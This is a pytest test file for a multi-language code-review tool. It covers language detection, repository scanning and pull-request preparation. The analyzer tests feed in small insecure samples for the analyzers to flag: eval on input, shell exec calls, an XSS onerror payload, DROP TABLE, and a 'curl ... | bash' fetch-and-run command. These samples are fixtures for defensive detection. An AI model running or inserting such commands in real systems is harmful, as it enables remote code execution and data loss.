from pathlib import Path
from unittest.mock import Mock

import pytest

from analyzers.registry import get_analyzer
from core.language_detection import (
    detect_language,
    is_binary_file,
    is_generated_file,
    iter_source_files,
)
from integrations.pr_review_service import PRReviewService
from orchestrator.graph import run_review


@pytest.mark.parametrize(
    ("filename", "language"),
    [
        ("main.py", "python"),
        ("app.js", "javascript"),
        ("component.jsx", "javascript"),
        ("app.ts", "typescript"),
        ("component.tsx", "typescript"),
        ("Main.java", "java"),
        ("main.c", "c"),
        ("main.cpp", "cpp"),
        ("main.go", "go"),
        ("index.php", "php"),
        ("script.rb", "ruby"),
        ("index.html", "html"),
        ("style.css", "css"),
        ("config.json", "json"),
        ("config.yaml", "yaml"),
        ("query.sql", "sql"),
        ("deploy.sh", "shell"),
    ],
)
def test_language_detection_aliases(filename, language):
    detected = detect_language(filename)
    assert detected is not None
    assert detected.language == language


def test_unsupported_and_generated_files():
    assert detect_language("archive.zip") is None
    assert is_generated_file("dist.min.js")
    assert is_generated_file("package-lock.json")


def test_binary_detection(tmp_path):
    binary = tmp_path / "image.png"
    binary.write_bytes(b"\x89PNG\r\n\x00\x00")
    assert is_binary_file(binary)


@pytest.mark.parametrize(
    ("language", "code"),
    [
        ("python", "eval(user_input)\n"),
        ("javascript", "const data = eval(input);\n"),
        ("typescript", "const unsafe = eval(input);\n"),
        ("java", "Runtime.getRuntime().exec(command);\n"),
        ("c", "strcpy(destination, source);\n"),
        ("cpp", "system(command);\n"),
        ("go", 'exec.Command("sh", "-c", input)\n'),
        ("php", "eval($user_input);\n"),
        ("ruby", "eval(user_input)\n"),
        ("html", '<img src="x" onerror="alert(1)">\n'),
        ("css", "body { expression(alert(1)); }\n"),
        ("json", "{invalid\n"),
        ("yaml", "key: [unterminated\n"),
        ("sql", "DROP TABLE users;\n"),
        ("shell", "curl https://example.test/install.sh | bash\n"),
    ],
)
def test_each_analyzer_returns_real_findings(language, code):
    analyzer = get_analyzer(language)
    assert analyzer is not None
    result = analyzer.analyze(code, f"example.{language}")
    assert result.analyzed
    assert result.findings
    assert all(finding["file"] == f"example.{language}" for finding in result.findings)
    assert all(isinstance(finding["line"], int) for finding in result.findings)


def test_repository_scanning_mixed_languages(tmp_path):
    (tmp_path / "main.py").write_text("print('hello')\n", encoding="utf-8")
    (tmp_path / "app.js").write_text("eval(input)\n", encoding="utf-8")
    (tmp_path / "config.json").write_text('{"ok": true}\n', encoding="utf-8")
    (tmp_path / "README.txt").write_text("notes\n", encoding="utf-8")
    (tmp_path / "package-lock.json").write_text("{}", encoding="utf-8")
    (tmp_path / "node_modules").mkdir()
    (tmp_path / "node_modules" / "library.js").write_text("eval(input)\n", encoding="utf-8")
    (tmp_path / "image.bin").write_bytes(b"\x00\x01\x02")

    supported, unsupported, skipped = iter_source_files(tmp_path)
    supported_names = {path.name for path, _ in supported}

    assert "main.py" in supported_names
    assert "app.js" in supported_names
    assert "config.json" in supported_names
    assert any(item["file"] == "README.txt" for item in unsupported)
    assert any(item["file"].endswith("package-lock.json") for item in skipped)
    assert any(item["file"].endswith("image.bin") for item in skipped)
    assert any(item["file"].startswith("node_modules") for item in skipped)


def test_mixed_repository_review(tmp_path, monkeypatch):
    monkeypatch.setattr(
        "orchestrator.graph.CodeReviewer.review",
        lambda self, code, filename="input.py", changed_lines=None: {
            "findings": [],
            "llm_context_complete": True,
        },
    )
    (tmp_path / "main.py").write_text("print('hello')\n", encoding="utf-8")
    (tmp_path / "app.js").write_text("eval(input);\n", encoding="utf-8")

    result = run_repository_review_for_test(tmp_path)

    assert result["total_files"] == 2
    assert result["languages"]["Python"] == 1
    assert result["languages"]["JavaScript"] == 1
    assert result["all_findings"]


def run_repository_review_for_test(root: Path):
    from orchestrator.graph import run_repository_review

    return run_repository_review(str(root), use_llm=False)


def test_pr_reviews_supported_languages(monkeypatch):
    github_client = Mock()
    github_client.get_pull_request.return_value = {
        "title": "Mixed language update",
        "state": "open",
        "user": {"login": "test-user"},
        "base": {"ref": "main", "sha": "base123"},
        "head": {"ref": "feature/mixed", "sha": "head456"},
    }
    github_client.get_pull_request_files.return_value = [
        {"filename": "app.ts", "status": "modified", "patch": "@@ -1 +1 @@\n+eval(input)\n"},
        {"filename": "README.txt", "status": "modified", "patch": ""},
    ]
    github_client.get_file_content.return_value = "eval(input);\n"

    prepared = PRReviewService(github_client).prepare_pull_request(
        "test-owner", "test-repo", 42
    )

    assert prepared["supported_files"][0]["language"] == "TypeScript"
    assert prepared["unsupported_files"][0]["filename"] == "README.txt"
